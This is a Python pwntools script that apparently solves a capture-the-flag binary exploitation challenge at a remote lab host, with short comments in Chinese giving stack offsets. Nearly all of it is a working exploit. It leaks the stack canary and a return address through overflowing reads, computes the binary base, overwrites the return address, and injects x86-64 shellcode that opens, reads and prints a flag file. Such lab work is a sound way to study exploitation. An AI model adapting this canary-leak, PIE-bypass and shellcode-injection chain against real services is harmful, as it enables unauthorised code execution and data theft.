from pwn import *

context.clear(arch = 'amd64')

shellcode_asm = """
    mov rax, 0x0047414c462f
    push rax
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 2
    syscall

    mov rdi, rax
    sub rsp, 0x40
    mov rsi, rsp
    mov rdx, 0x40
    xor rax, rax
    syscall

    mov rdi, 1
    mov rsi, rsp
    mov rdx, rax
    mov rax, 1
    syscall

    add rsp, 0x48
    mov rax, 60
    xor rdi, rdi
    syscall
"""
shellcode = asm(shellcode_asm)

HOST = "up.zoolab.org"
PORT = 12343

io = remote(HOST, PORT)

# buf1 在 -0x90，canary 在 -0x8
# canary 只有 7 byte，不能只打 0x88
io.recvuntil(b"What's your name? ")
io.send(b'A' * 0x89)
io.recvuntil(b"Welcome, ")

received_data = io.recvuntil(b"\nWhat's the room number? ", drop=True)
leaked_canary_bytes = received_data[0x89 : 0x89 + 7]
leaked_canary_bytes = b'\x00' + leaked_canary_bytes
leaked_canary = u64(leaked_canary_bytes)

# buf2 在 -0x60，return address 在 +0x8
io.send(b'B' * 0x68)
io.recvuntil(b"The room number is: ")
received_data = io.recvuntil(b"\nWhat's the customer's name? ", drop=True)
leaked_rip_bytes = received_data[0x68 :]
if len(leaked_rip_bytes) < 8:
    leaked_rip_bytes += b'\x00' * (8 - len(leaked_rip_bytes))
leaked_rip = u64(leaked_rip_bytes)
binary_base = leaked_rip - 0x9cbc
actual_msg_addr = binary_base + 0xef220

# buf3 + canary + sfp(8) + return address
overflow_payload = b'C' * 0x28
overflow_payload += p64(leaked_canary)
overflow_payload += p64(0x1111111111111111)
overflow_payload += p64(actual_msg_addr)
io.send(overflow_payload)

io.recvuntil(b"Leave your message: ")
io.send(shellcode)

io.recvuntil(b"Thank you!\n")
flag = io.recvall(timeout=5)
print("FLAG:", flag.decode(errors='ignore'))

io.close()